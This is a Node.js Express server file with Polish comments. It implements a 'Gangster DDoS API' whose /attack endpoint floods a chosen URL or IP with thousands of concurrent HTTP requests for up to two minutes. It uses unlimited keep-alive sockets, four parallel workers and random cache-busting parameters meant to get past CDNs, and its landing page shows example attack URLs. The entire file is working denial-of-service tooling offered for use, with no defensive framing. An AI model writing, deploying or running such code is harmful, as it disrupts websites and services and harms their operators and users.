// index.js
const express = require('express');
const http = require('http');
const https = require('https');
const { URL } = require('url');

const app = express();
app.use(express.json());

// agent z keep-alive, dużo socketów naraz
const httpAgent = new http.Agent({ keepAlive: true, maxSockets: Infinity });
const httpsAgent = new https.Agent({ keepAlive: true, maxSockets: Infinity });

// pojedynczy strzał
function shoot(targetUrl, method = 'GET') {
  return new Promise((resolve) => {
    try {
      const u = new URL(targetUrl);
      const lib = u.protocol === 'https:' ? https : http;
      const agent = u.protocol === 'https:' ? httpsAgent : httpAgent;

      const opts = {
        method,
        hostname: u.hostname,
        port: u.port || (u.protocol === 'https:' ? 443 : 80),
        path: u.pathname + u.search,
        agent,
        headers: {
          'User-Agent': 'Mozilla/5.0 (GangsterBot/1.0)',
          'Accept': '*/*',
          'Connection': 'keep-alive',
        },
        timeout: 5000,
      };

      const req = lib.request(opts, (res) => {
        res.on('data', () => {});
        res.on('end', () => resolve(res.statusCode));
      });
      req.on('error', () => resolve(null));
      req.on('timeout', () => { req.destroy(); resolve(null); });
      req.end();
    } catch (e) {
      resolve(null);
    }
  });
}

// endpoint /attack
app.get('/attack', async (req, res) => {
  const target = req.query.url || req.query.ip;
  if (!target) return res.status(400).json({ error: 'podaj ?url= lub ?ip=' });

  const duration = Math.min(parseInt(req.query.time || '30'), 120);
  const threads = Math.min(parseInt(req.query.threads || '1000'), 5000);
  const method = (req.query.method || 'GET').toUpperCase();

  const isIp = !target.startsWith('http') && /^\d+\.\d+\.\d+\.\d+/.test(target);
  const base = isIp ? `http://${target}/` : target;

  const endTime = Date.now() + duration * 1000;
  let sent = 0, ok = 0;

  async function worker() {
    while (Date.now() < endTime) {
      const batch = [];
      for (let i = 0; i < threads; i++) {
        // cache buster – omiń CDN
        const url = base + (base.includes('?') ? '&' : '?') + 'r=' + Math.random().toString(36).slice(2);
        sent++;
        batch.push(shoot(url, method).then((s) => { if (s) ok++; }));
      }
      await Promise.all(batch);
    }
  }

  // 4 workery = 4x więcej równolegle
  await Promise.all([worker(), worker(), worker(), worker()]);

  res.json({ status: 'done', target: base, duration_s: duration, threads, sent, ok, method });
});

app.get('/', (req, res) => {
  res.send(`
    <h1>💀 Gangster DDoS API</h1>
    <p>/attack?url=https://cel.com&time=30&threads=1000&method=GET</p>
    <p>/attack?ip=1.2.3.4:80&time=30&threads=1000</p>
  `);
});

app.get('/health', (req, res) => res.send('ok'));

const PORT = process.env.PORT || 10000;
app.listen(PORT, () => console.log(`Gangster API on ${PORT}`));